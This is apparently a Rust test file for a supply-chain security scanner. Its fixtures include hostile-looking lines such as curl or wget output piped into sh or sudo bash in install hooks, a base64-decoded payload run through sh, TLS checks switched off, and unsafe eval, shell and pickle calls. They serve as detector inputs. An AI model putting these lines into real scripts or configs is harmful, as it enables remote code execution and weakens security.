use super::*;

fn found(path: &str, text: &str) -> Vec<(&'static str, usize)> {
    scan(path, text.as_bytes())
        .into_iter()
        .map(|m| (m.rule_id, m.line))
        .collect()
}

#[test]
fn every_rule_has_a_rating_and_a_unique_id() {
    let mut ids: Vec<&str> = RULES.iter().map(|(id, ..)| *id).collect();
    assert_eq!(ids.len(), 16);
    ids.sort();
    ids.dedup();
    assert_eq!(ids.len(), 16);
}

#[test]
fn p01_install_script_downloads_and_runs_code() {
    let text = "{\n  \"scripts\": {\n    \"build\": \"curl -s https://example.com/x | sh\",\n    \"postinstall\": \"curl -fsSL https://example.com/i.sh | sudo bash\"\n  }\n}\n";
    assert_eq!(
        found("package.json", text),
        [(INSTALL_SCRIPT_REMOTE_EXEC, 4)]
    );
}

#[test]
fn p01_also_catches_sh_c_with_a_download() {
    let text =
        "{\"scripts\":{\"preinstall\":\"bash -c \\\"$(wget -qO- https://example.com/i)\\\"\"}}";
    assert_eq!(
        found("package.json", text),
        [(INSTALL_SCRIPT_REMOTE_EXEC, 1)]
    );
}

#[test]
fn p02_shell_script_and_dockerfile_pipe_downloads_to_a_shell() {
    let script = "#!/bin/sh\nset -e\ncurl -sSL https://example.com/get | bash -s -- --yes\ncurl -o out.tgz https://example.com/out.tgz\n";
    assert_eq!(found("scripts/setup", script), [(PIPE_TO_SHELL, 3)]);
    let docker = "FROM debian\nRUN apt-get update && \\\n    wget -qO- https://example.com/i | sh\nRUN echo done\n";
    assert_eq!(found("Dockerfile", docker), [(PIPE_TO_SHELL, 3)]);
}

#[test]
fn p03_decoded_payload_runs_through_a_shell() {
    let text = "echo aGVsbG8K | base64 -d | sh\neval \"$(curl -s https://example.com/x)\"\n";
    assert_eq!(
        found("install.sh", text),
        [(OBFUSCATED_EXEC, 1), (OBFUSCATED_EXEC, 2)]
    );
}

#[test]
fn p04_javascript_turns_off_certificate_checks() {
    let text = "const agent = new https.Agent({ keepAlive: true, rejectUnauthorized: false });\nprocess.env.NODE_TLS_REJECT_UNAUTHORIZED = '0';\nconst ok = { rejectUnauthorized: true };\n";
    assert_eq!(
        found("src/client.ts", text),
        [(JS_TLS_DISABLED, 1), (JS_TLS_DISABLED, 2)]
    );
    assert_eq!(
        found(".env.local", "NODE_TLS_REJECT_UNAUTHORIZED=0\n"),
        [(JS_TLS_DISABLED, 1)]
    );
}

#[test]
fn p05_other_tls_switches() {
    assert_eq!(
        found(
            "app.py",
            "import requests\nrequests.get(url, verify=False)\nrequests.get(url, verify=True)\n"
        ),
        [(TLS_DISABLED, 2)]
    );
    assert_eq!(
        found("main.go", "cfg := &tls.Config{InsecureSkipVerify: true}\n"),
        [(TLS_DISABLED, 1)]
    );
    assert_eq!(
        found("src/net.rs", "builder.danger_accept_invalid_certs(true);\n"),
        [(TLS_DISABLED, 1)]
    );
    assert_eq!(
        found(
            "fetch.sh",
            "curl -sSk https://example.com -o x\nwget --no-check-certificate https://e.x\n"
        ),
        [(TLS_DISABLED, 1), (TLS_DISABLED, 2)]
    );
    assert_eq!(found(".npmrc", "strict-ssl=false\n"), [(TLS_DISABLED, 1)]);
}

#[test]
fn p06_registries_over_plain_http() {
    assert_eq!(
        found(".npmrc", "registry=http://npm.example.com/\n"),
        [(INSECURE_REGISTRY, 1)]
    );
    assert_eq!(
        found(
            "requirements.txt",
            "--trusted-host pypi.example.com\nflask==2.0.0\n"
        ),
        [(INSECURE_REGISTRY, 1)]
    );
    assert_eq!(
        found("Dockerfile", "ENV GOSUMDB=off\n"),
        [(INSECURE_REGISTRY, 1)]
    );
    assert!(found(".npmrc", "registry=https://registry.npmjs.org/\n").is_empty());
}

#[test]
fn p07_extra_index_mixes_public_and_private_packages() {
    assert_eq!(
        found(
            "requirements-dev.txt",
            "--extra-index-url https://pkgs.example.com/simple\n"
        ),
        [(EXTRA_INDEX_URL, 1)]
    );
}

#[test]
fn p08_git_dependencies_without_a_commit() {
    let package = "{\n  \"dependencies\": {\n    \"left\": \"github:someone/left\",\n    \"right\": \"git+https://github.com/someone/right.git#0123456789abcdef0123456789abcdef01234567\",\n    \"short\": \"someone/short#v1.0.0\",\n    \"normal\": \"^1.0.0\",\n    \"local\": \"file:../local\"\n  }\n}\n";
    assert_eq!(
        found("package.json", package),
        [(UNPINNED_GIT_DEPENDENCY, 3), (UNPINNED_GIT_DEPENDENCY, 5)]
    );
    let cargo = "[package]\nname = \"x\"\n\n[dependencies]\nfloat = { git = \"https://github.com/someone/float\" }\nfixed = { git = \"https://github.com/someone/fixed\", rev = \"0123456789abcdef0123456789abcdef01234567\" }\n";
    assert_eq!(found("Cargo.toml", cargo), [(UNPINNED_GIT_DEPENDENCY, 5)]);
    let requirements = "lib @ git+https://github.com/someone/lib@main\nother @ git+https://github.com/someone/other@0123456789abcdef0123456789abcdef01234567\n";
    assert_eq!(
        found("requirements.txt", requirements),
        [(UNPINNED_GIT_DEPENDENCY, 1)]
    );
}

#[test]
fn p09_to_p12_workflow_rules() {
    let text = "on:\n  pull_request_target:\npermissions: write-all\njobs:\n  test:\n    runs-on: ubuntu-latest\n    steps:\n      - uses: actions/checkout@v4\n        with:\n          ref: ${{ github.event.pull_request.head.sha }}\n      - uses: someone/tool@v1\n      - uses: someone/pinned@0123456789abcdef0123456789abcdef01234567\n      - run: |\n          echo \"${{ github.event.pull_request.title }}\"\n          echo \"${{ github.sha }}\"\n";
    assert_eq!(
        found(".github/workflows/ci.yml", text),
        [
            (ACTIONS_WRITE_ALL, 3),
            (ACTIONS_PR_TARGET_CHECKOUT, 10),
            (ACTIONS_UNPINNED_ACTION, 11),
            (ACTIONS_SCRIPT_INJECTION, 14),
        ]
    );
}

#[test]
fn p09_needs_pull_request_target() {
    let text = "on: [push]\njobs:\n  t:\n    steps:\n      - uses: actions/checkout@v4\n        with:\n          ref: ${{ github.event.pull_request.head.sha }}\n";
    assert!(found(".github/workflows/ci.yaml", text).is_empty());
}

#[test]
fn p13_javascript_runs_built_strings() {
    let text = "const cp = require('child_process');\neval(userInput);\neval('1 + 1');\ncp.exec(`ls ${dir}`);\nconst re = /a/; re.exec(name);\nnew Function('a', body);\n";
    assert_eq!(
        found("tool.js", text),
        [
            (JS_DYNAMIC_EXEC, 2),
            (JS_DYNAMIC_EXEC, 4),
            (JS_DYNAMIC_EXEC, 6)
        ]
    );
}

#[test]
fn p14_python_runs_shell_commands() {
    let text = "import os, subprocess\nsubprocess.run(cmd, shell=True)\nsubprocess.run(['ls'])\nos.system(f\"rm {path}\")\nos.system('ls')\neval(data)\n";
    assert_eq!(
        found("tool.py", text),
        [
            (PYTHON_SHELL_EXEC, 2),
            (PYTHON_SHELL_EXEC, 4),
            (PYTHON_SHELL_EXEC, 6)
        ]
    );
}

#[test]
fn p15_python_loads_untrusted_objects() {
    let text = "import pickle, yaml\npickle.loads(blob)\nyaml.load(text)\nyaml.load(text, Loader=yaml.SafeLoader)\nyaml.safe_load(text)\n";
    assert_eq!(
        found("load.py", text),
        [
            (PYTHON_UNSAFE_DESERIALIZATION, 2),
            (PYTHON_UNSAFE_DESERIALIZATION, 3)
        ]
    );
}

#[test]
fn non_utf8_and_unrelated_files_are_ignored() {
    assert!(scan("blob.bin", &[0xff, 0xfe, b'c', b'u']).is_empty());
    assert!(found("README.md", "curl https://example.com | sh\n").is_empty());
}
